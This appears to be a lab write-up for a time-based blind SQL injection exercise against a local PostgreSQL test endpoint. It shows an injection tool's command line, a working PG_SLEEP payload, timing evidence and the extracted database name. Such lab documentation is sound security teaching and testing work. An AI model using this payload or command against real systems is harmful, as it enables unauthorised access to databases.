# LAB-12 — PostgreSQL time-based blind

**Target** `http://127.0.0.1:8000/pg/time?id=1`
**Transcript** [`../transcripts/LAB-12-postgres-time-based.txt`](../transcripts/LAB-12-postgres-time-based.txt)

## The sink

As in LAB-03: query executed, result discarded, errors swallowed, identical
response every time. Only latency leaks.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/pg/time?id=1" -t T -b --flush-session \
      --threads 4 --time-sec 2 --current-db
```

## Result

```
  Backend  : PostgreSQL
  Payload  :  AND 4564=(SELECT 4564 FROM PG_SLEEP(2))
  Evidence : baseline mean=0.01s stddev=0.00s max=0.01s threshold=1.51s;
             sleep(0) avg 0.02s, sleep(2) avg 2.02s, sleep(4) 4.02s
             — delay scales with the injected value

[INFO] current database: 'public'
```

`PG_SLEEP` rather than `SLEEP`, selected from the PostgreSQL payload set — and
the backend was identified as PostgreSQL from timing behaviour alone, with no
error text and no content difference to go on.

The same scaling confirmation as LAB-03 applies: `sleep(0)` fast, `sleep(2)` ≈2s,
`sleep(4)` ≈4s. 167 requests, 43.7s.
